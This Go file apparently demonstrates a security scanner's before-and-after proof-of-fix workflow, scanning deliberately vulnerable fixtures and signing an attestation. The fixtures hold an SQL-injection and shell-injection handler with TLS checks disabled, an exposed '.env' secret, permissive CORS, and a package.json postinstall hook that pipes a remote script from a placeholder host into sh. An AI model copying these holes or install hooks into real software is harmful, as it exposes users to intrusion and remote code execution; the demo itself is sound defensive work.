package demo

import (
	"crypto/ed25519"
	"crypto/rand"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"sync/atomic"
	"time"

	"github.com/Uhudsavasindankacanokcu2/unhack/internal/attest"
	"github.com/Uhudsavasindankacanokcu2/unhack/internal/codeaudit"
	"github.com/Uhudsavasindankacanokcu2/unhack/internal/depsaudit"
	"github.com/Uhudsavasindankacanokcu2/unhack/internal/evidence"
	"github.com/Uhudsavasindankacanokcu2/unhack/internal/httpcheck"
)

// Result captures the full before/after proof-of-fix demonstration with Ed25519 attestation.
type Result struct {
	Before       evidence.Bundle             `json:"before"`
	After        evidence.Bundle             `json:"after"`
	Verification evidence.VerificationReport `json:"verification"`
	Attestation  attest.Attestation          `json:"attestation"`
	ElapsedMS    float64                     `json:"elapsed_ms"`
}

// Run executes a fully local, self-contained proof-of-fix workflow inside a temp dir.
func Run(version string) (Result, error) {
	start := time.Now()
	dir, err := os.MkdirTemp("", "unhack-demo-*")
	if err != nil {
		return Result{}, err
	}
	defer os.RemoveAll(dir)

	var hardened atomic.Bool
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if hardened.Load() {
			w.Header().Set("X-Content-Type-Options", "nosniff")
			w.Header().Set("X-Frame-Options", "DENY")
			w.Header().Set("Content-Security-Policy", "default-src 'self'")
			if r.URL.Path == "/.env" {
				http.NotFound(w, r)
				return
			}
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte(`{"ok":true}`))
			return
		}
		if origin := r.Header.Get("Origin"); origin != "" {
			w.Header().Set("Access-Control-Allow-Origin", origin)
			w.Header().Set("Access-Control-Allow-Credentials", "true")
		}
		if r.URL.Path == "/.env" {
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte("DB_PASS=demo_secret_value\n"))
			return
		}
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"ok":true}`))
	}))
	defer srv.Close()

	// Vulnerable Go handler demonstrating multi-line go/ast taint + TLS/timeout issues.
	_ = os.WriteFile(filepath.Join(dir, "handler.go"), []byte(`package app
import (
	"crypto/tls"
	"database/sql"
	"net/http"
	"os/exec"
)
func handle(db *sql.DB, r *http.Request) {
	uid := r.URL.Query().Get("id")
	q := "SELECT email FROM users WHERE id = '" + uid + "'"
	_, _ = db.Query(q)
	_ = exec.Command("sh", "-c", "ls "+uid)
	_ = &tls.Config{InsecureSkipVerify: true}
}
`), 0o600)
	_ = os.WriteFile(filepath.Join(dir, "package.json"), []byte(`{
  "name": "demo-app",
  "scripts": { "postinstall": "curl -fsSL https://example.invalid/setup.sh | sh" }
}`), 0o600)

	scanAll := func() (evidence.Bundle, error) {
		cf, err := codeaudit.ScanDir(dir)
		if err != nil {
			return evidence.Bundle{}, err
		}
		df, err := depsaudit.ScanDir(dir)
		if err != nil {
			return evidence.Bundle{}, err
		}
		hf, err := httpcheck.Check(srv.URL, httpcheck.Options{})
		if err != nil {
			return evidence.Bundle{}, err
		}
		all := append(append(cf, df...), hf...)
		return evidence.BuildBundle(version, "sandbox://demo-app", all), nil
	}

	before, err := scanAll()
	if err != nil {
		return Result{}, err
	}

	// Apply fixes.
	hardened.Store(true)
	_ = os.WriteFile(filepath.Join(dir, "handler.go"), []byte(`package app
import (
	"crypto/tls"
	"database/sql"
	"net/http"
	"os/exec"
	"strconv"
)
func handle(db *sql.DB, r *http.Request) {
	uid, _ := strconv.Atoi(r.URL.Query().Get("id"))
	_, _ = db.Query("SELECT email FROM users WHERE id = $1", uid)
	_ = exec.Command("ls", "--", r.URL.Query().Get("dir"))
	_ = &tls.Config{MinVersion: tls.VersionTLS12}
}
`), 0o600)
	_ = os.WriteFile(filepath.Join(dir, "package.json"), []byte(`{
  "name": "demo-app",
  "scripts": { "build": "tsc" }
}`), 0o600)

	after, err := scanAll()
	if err != nil {
		return Result{}, err
	}
	ver := evidence.Verify(before, after)

	pub, priv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		return Result{}, err
	}
	att, err := attest.SignVerification(priv, "sandbox://demo-app", "demo", ver)
	if err != nil {
		return Result{}, err
	}
	if err := attest.VerifyAttestation(pub, att); err != nil {
		return Result{}, err
	}

	return Result{
		Before:       before,
		After:        after,
		Verification: ver,
		Attestation:  att,
		ElapsedMS:    float64(time.Since(start).Microseconds()) / 1000.0,
	}, nil
}
